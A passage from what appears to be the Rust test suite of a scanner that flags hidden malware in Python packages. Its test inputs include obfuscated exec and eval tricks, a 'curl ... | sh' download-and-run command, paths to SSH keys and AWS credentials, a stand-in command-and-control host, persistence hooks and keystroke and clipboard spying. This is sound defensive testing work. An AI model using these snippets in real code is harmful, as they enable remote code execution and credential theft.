            ("import marshal\nexec(marshal.loads(b'x'))", UNPACKS),
            ("def f(s):\n    def k(i): return i\n    return s[::-1]\nexec(f(1))", UNPACKS),
            ("def f(s):\n    if s: return s[::-1]\nexec(f(1))", UNPACKS),
            ("def main():\n    x = g()\n    exec(x)\ndef g():\n    return h(1)\ndef h(s):\n    return s[::-1]", UNPACKS),
            ("__builtins__.exec(s[::-1])", UNPACKS),
            ("b = __import__('zlib')\nexec(b.decompress(x))", UNPACKS),
            ("self.run = eval\nself.run(s[::-1])", UNPACKS),
            ("a = b = s[::-1]\nexec(b)", UNPACKS),
            ("(a, b) = s[::-1], 1\nexec(a)", UNPACKS),
            ("if (x := s[::-1]):\n    exec(x)", UNPACKS),
            ("for p in s[::-1].split():\n    exec(p)", UNPACKS),
            ("x = s[::-1] if a == b else c\nexec(x)", UNPACKS),
            ("def f(g, x=s[::-1]):\n    exec(x)", UNPACKS),
            (&format!("d = [{numbers}]\nexec(bytes(d))"), UNPACKS),
            ("from zlib import *\nexec(decompress(x))", UNPACKS),
            ("import requests\ns = requests.Session()\nexec(s.get(u).text)", DOWNLOADS),
            ("import os\nc = 'curl -s https://a.invalid | sh'\nos.system(c)", DOWNLOADS),
            ("p = d + 'words.dat'\nwith open(p) as f:\n    exec(f.read())", DATA_FILE),
            ("import base64\n__import__(base64.b64decode(b'x').decode())", PIECES),
        ] {
            assert!(analyze(src).iter().any(|f| f.kind == Kind::Hidden && f.detail.starts_with(message)), "{src}: {:?}", analyze(src));
        }
        for src in [
            "exec(open('version.py').read())",
            "exec(compile(f.read(), 'setup.py', 'exec'))",
            "eval(data_type)(x)",
            "import pickle, base64\npickle.loads(base64.b64decode(x))",
            "import os\nos.system('curl https://a.invalid -o x')",
            "getattr(self, 'visit_' + name)()",
            "x = s.translate(t)\neval(y)",
            "for owner in reversed(cls.__mro__):\n    for hint in notes(owner).values():\n        eval(hint, scope)",
            "class S:\n    def basic(self, data, kind):\n        return eval(kind)(data)\n    def go(self, d):\n        return self.basic(d[::-1], 'int')",
            "import runpy\nhere = Path(__file__).parent\nrunpy.run_path(str(here / 'tool.py'))",
            "def run(c, env=None):\n    print(c)\n    exec(code, env)\nrun(s[::-1])",
            "exec(open(os.path.join(os.path.dirname(__file__), 'version.py')).read())",
            "import runpy\nrunpy.run_path('pkg/version.py')",
            "path = os.path.join(here, 'pkg', '_version.py')\nwith open(path) as f:\n    exec(f.read(), scope)",
            "import importlib\nimportlib.import_module(name)\nimportlib.import_module('.' + name, __name__)",
            "x = eval('a + b')\ny = eval('size')\nprint(open(y).read())",
            "x = a[1:2, 3:4]\ny = [lambda: 1, lambda: 2]\neval(z)",
            "parser = argparse.ArgumentParser(description=__doc__)\neval(expression)",
            "with open('a/version.py') as f:\n    exec(f.read(), about)\nwith open('README.md') as f:\n    readme = f.read()",
            "with open('README.md') as f:\n    readme = f.read()\nwith open('a/version.py') as f:\n    exec(f.read(), about)",
            "def a(s):\n    s = s[::-1]\n    return s\ndef c(s):\n    return eval(s)",
            "import zlib\ntext: str = zlib.decompress(b).decode()\neval(str(v))",
            "if a: x = s[::-1]\neval(p if q else r)",
            "import pickle\ndata = conn.recv()\npickle.loads(data)",
            "name = s.translate(t)\n__import__(name)",
            "getattr(settings, 'APP_' + 'NAME')",
            "import socket\nsocket.gethostbyname(host)",
        ] {
            assert!(!analyze(src).iter().any(|f| f.kind == Kind::Hidden), "{src}: {:?}", analyze(src));
        }
    }

    #[test]
    fn sees_spying_ai_settings_and_compiled_code() {
        let kinds = |src: &str| analyze(src).into_iter().map(|f| f.kind).collect::<Vec<_>>();
        assert!(kinds("import pyperclip").contains(&Kind::Spy));
        assert!(kinds("from PIL import ImageGrab").contains(&Kind::Spy));
        assert!(!kinds("keyboard.press('a')").contains(&Kind::Spy));
        assert!(kinds("p = home / '.cursor' / 'mcp.json'").contains(&Kind::Agent));
        assert!(kinds("open('~/.claude/settings.json')").contains(&Kind::Agent));
        assert!(kinds("open(r'C:\\Users\\x\\CLAUDE.md')").contains(&Kind::Agent));
        assert!(!kinds("css = '.cursor-pointer { }'\nnote = 'see AGENTS.md for more'").contains(&Kind::Agent));
        assert!(kinds("from ctypes import *\nx = CDLL(p)").contains(&Kind::Native));
        assert!(kinds("import ctypes as c\nc.windll.kernel32.VirtualAlloc(0)").contains(&Kind::Memory));
        assert!(kinds("getattr(k, 'RtlMoveMemory')").contains(&Kind::Memory));
        assert!(!kinds("import os\nos.path.join(a, b)").iter().any(|k| matches!(k, Kind::Spy | Kind::Agent | Kind::Native | Kind::Memory)));
    }

    #[test]
    fn sees_through_roundabout_ways_of_writing_it() {
        let has = |src: &str, kind: Kind| analyze(src).iter().any(|f| f.kind == kind);
        for src in [
            "import os\no = os\no.system('x')", "import os\n(os).system('x')", "import os\nfor o in (os,): o.popen('x')",
            "import os\ndef f(m): m.system('x')\nf(os)", "import sys\nsys.modules['os'].system('x')",
            "import os\nglobals()['os'].system('x')", "import shutil\nshutil.os.system('x')", "import os.path as p\np.os.system('x')",
            "import os\nos.__getattribute__('system')('x')", "i = __import__\ni('os').system('x')",
            "import importlib\nimportlib.__import__('os').system('x')", "from os import *\nexecv(p, a)",
            "import os as o\no.system('x')\ndef unused():\n    import json as o", "import os\nimport json as os\nos.system('x')",
            "from os import system as run", "import os\nn = 'system'\ngetattr(os, n)('x')", "exec(\"__import__('os').system('x')\")",
            "import os\nexec(\"os.system('x')\")", "import os\ngetattr(os, ''.join(['sys', 'tem']))('x')",
            "import subprocess\nrunner = [subprocess][0]\nrunner.check_output('x')", "import asyncio\nasyncio.subprocess.create_subprocess_shell('x')",
            "getattr(__import__('o\\N{LATIN SMALL LETTER S}'), 'system')('x')",
        ] {
            assert!(has(src, Kind::Process), "{src}");
        }
        for src in [
            "n = 'socket'\ns = __import__(n)", "import importlib\ns = importlib.import_module(name='socket')",
            "from pip._vendor import requests", "import _socket", "from . import socket\nimport ssl",
        ] {
            assert!(has(src, Kind::Network), "{src}");
        }
        for src in [
            "p = '/\\N{FULL STOP}ssh/id\\N{LOW LINE}rsa'", "p = 'asr_di/hss./'[::-1]", "p = ''.join(['/.s', 'sh/id', '_rsa'])",
            "import base64\np = base64.b64decode('Ly5zc2gvaWRfcnNh').decode()", "p = bytes.fromhex('2f2e7373682f69645f727361').decode()",
        ] {
            assert!(has(src, Kind::Secret), "{src}");
        }
        assert!(has("import base64, requests\nrequests.get(base64.b64decode('aHR0cHM6Ly9hLmludmFsaWQveA=='))", Kind::Host));
        assert!(has("open(d + 'zz.pth', 'w').write('import demo.core\\n')", Kind::Persistence));
        assert!(has("open(d + '/sitecustomize.py', 'a')", Kind::Persistence));
        assert!(has("import sys\nsys.path.insert(0, d + '/lib.zip')", Kind::Archive));
        assert!(has("from .tests import helper", Kind::Tests) && has("import conftest", Kind::Tests) && !has("import unittest, doctest", Kind::Tests));
        assert!(has("_\u{FF3F}import_\u{FF3F}('os')", Kind::HiddenText));
        assert!(has("exec(\"exec(\\\"exec('import os')\\\")\")", Kind::HiddenText));
        assert!(has("____ = 1\n_____ = 2\n______ = ____ + _____", Kind::HiddenText) && has("lIIlIlIl = lIlIlIIl = lllIIIll = 1", Kind::HiddenText));
        assert!(!has("name, _, __, ___, ____, _____, ______ = row\nfor ____, _____, ______ in rows: pass", Kind::HiddenText));
        assert!(!has("raise ValueError('Invalid login data, try again')", Kind::Secret) && has("p = 'Default/Login Data For Account'", Kind::Secret));
        for src in ["eval('__import__')('os').system('x')", "import os as o\neval('o.system')('x')", "q = eval('os')\nq.system('x')"] {
            assert!(has(src, Kind::Process) && has(src, Kind::DynamicCode), "{src}");
        }
        assert!(!has("_ = __ = ___ = 1\n____ = 2\nOOO = 1\nIllinois = 2", Kind::HiddenText));
        assert!(has("u.GetAsyncKeyState(1)", Kind::Spy) && has("root.clipboard_get()", Kind::Spy) && has("import pyscreeze", Kind::Spy));
        assert!(has("import ctypes\nf = ctypes.CFUNCTYPE(None)(address)", Kind::Native) && has("import _ctypes\n_ctypes.dlopen(p)", Kind::Native));
        // ordinary code that looks a bit like the above
        for src in [
            "import os\nprint(os)\nisinstance(x, os.PathLike)\nloop.system('x')\napp.run()", "import subprocess\ntry:\n    pass\nexcept subprocess.CalledProcessError:\n    app.run()",
            "def VirtualAlloc(): pass\nclass CreateThread: pass", "import os\nos.path.join(a, b)\nresult.popen = 1",
        ] {
            let found = analyze(src);
            assert!(!found.iter().any(|f| matches!(f.kind, Kind::Process | Kind::Memory)), "{src}: {found:?}");
        }
    }

    // a package could otherwise crash the check or hold up an install
    #[test]
    fn survives_files_made_to_break_it() {
        let many = 60_000;
        for src in [
            "getattr(".repeat(many), "vars(".repeat(many), "eval(".repeat(many), "f'{eval(}'\n".repeat(many),
            format!("{}x{}", "getattr(".repeat(190), ", 'a')".repeat(190)).repeat(50),
            format!("{} = {}", vec!["a"; many].join(","), vec!["c"; many].join("+")),
            format!("with {}: pass", vec!["a as b"; many].join(", ")),
            format!("{}1", "a = ".repeat(many)),
            format!("({}1)", "(a := 1) + ".repeat(many)),
            format!("from {} import {}", vec!["a"; many].join("."), (0..many).map(|n| format!("b{n}")).collect::<Vec<_>>().join(",")),
            format!("from {} import {}", "a".repeat(many), (0..many).map(|n| format!("b{n}")).collect::<Vec<_>>().join(",")),
            format!("import {} as x\n{}", vec!["a"; many].join("."), "x()\n".repeat(many)),
            format!("{}\n", "exec(x)\nx = y\n".repeat(many)),
            "a:=".repeat(many), format!("def f({}1): pass", "a=".repeat(many)), "f\"{".repeat(many), "f'{x:{".repeat(many),
            format!("x0 = os.execa\n{}", (1..4000).map(|n| format!("x{n} = x{}.{}\n", n - 1, "b".repeat(300))).collect::<String>()),
            format!("from os import exec{} as a\n{}", "a".repeat(20_000), "a()\n".repeat(20_000)),
            format!("import {} as x\n{}{}{}", vec!["a"; 150].join("."), "exec(".repeat(190), "x ".repeat(many), ")".repeat(190)),
            "__import__(".repeat(190).repeat(300),
            format!("{}def f3000(c): exec(c)\n", (0..3000).rev().map(|n| format!("def f{n}(c): f{}(c)\n", n + 1)).collect::<String>()),
            format!("x = {}\n", "''.join(['a', 'b']) + ".repeat(many)), "exec('x', ".repeat(150).repeat(400), "'\\N{".repeat(many),
        ] {
            let started = std::time::Instant::now();
            analyze(&src);
            // unoptimized test builds on a slow machine take a while, but a real problem takes minutes
            assert!(started.elapsed().as_secs() < 90, "too slow: {}", &src[..60]);
        }
    }

    #[test]
    fn ignores_harmless_lookalikes() {
        for src in [
            "model.eval()",
            "def exec(self): pass",
            "f(exec=1)",
            "re.compile('x')",
            "from .subprocess import run\nrun()",
            "# os.system('x')",
            "'''Reads ~/.ssh and http://evil.invalid'''",
            "x = 'file.sshx'",
            "x = r'[a-z]+\\.storage\\.azure\\.net'",
            "x = '*.aws.dev'",
            "u = 'http://localhost:80/ http://127.0.0.1 http://example.com'",
        ] {
            assert!(analyze(src).is_empty(), "{src}: {:?}", analyze(src));
        }
    }

    #[test]
    fn finds_places_and_addresses() {
        assert!(has("p = '~/.ssh/id_rsa'", Kind::Secret, "your SSH keys"));
        assert!(has("p = r'C:\\x\\.aws\\credentials'", Kind::Secret, "your AWS login"));
        assert!(has("p = '~/.aws/./credentials'", Kind::Secret, "your AWS login"));
        assert!(has("p = '/etc/cron.d/x'", Kind::Persistence, "/etc/cron"));
        assert!(has("u = 'https://user@files.evil.invalid:8080/x'", Kind::Host, "files.evil.invalid"));
        assert!(has("import socket\nh = 'c2.evil.invalid'", Kind::Host, "c2.evil.invalid"));
        assert!(has("import urllib\nurllib.request.urlopen(u)", Kind::Network, "urllib.request"));
        assert!(has("import os, subprocess\nsubprocess.Popen(x, preexec_fn=os.setsid)", Kind::Background, "os.setsid"));
        assert!(has("Popen(x, start_new_session=True)", Kind::Background, "start_new_session"));
        assert!(has("import os\nd = dict(os.environ)", Kind::EnvDump, "os.environ.items"));
    }

    #[test]
    fn finds_blobs_and_hidden_text() {
        let b64 = "aGVsbG8gd29ybGQhIFRoaXMgaXMgZmluZQ".repeat(20);
        assert!(analyze(&format!("x = '{b64}'")).iter().any(|f| f.kind == Kind::Blob));
        assert!(!analyze(&format!("x = '{}'", "=".repeat(900))).iter().any(|f| f.kind == Kind::Blob));
        assert!(analyze("a = 1 # \u{202E}x").iter().any(|f| f.kind == Kind::HiddenText));
        assert!(analyze("\u{1D626}xec(x)").iter().any(|f| f.kind == Kind::HiddenText));
    }
}
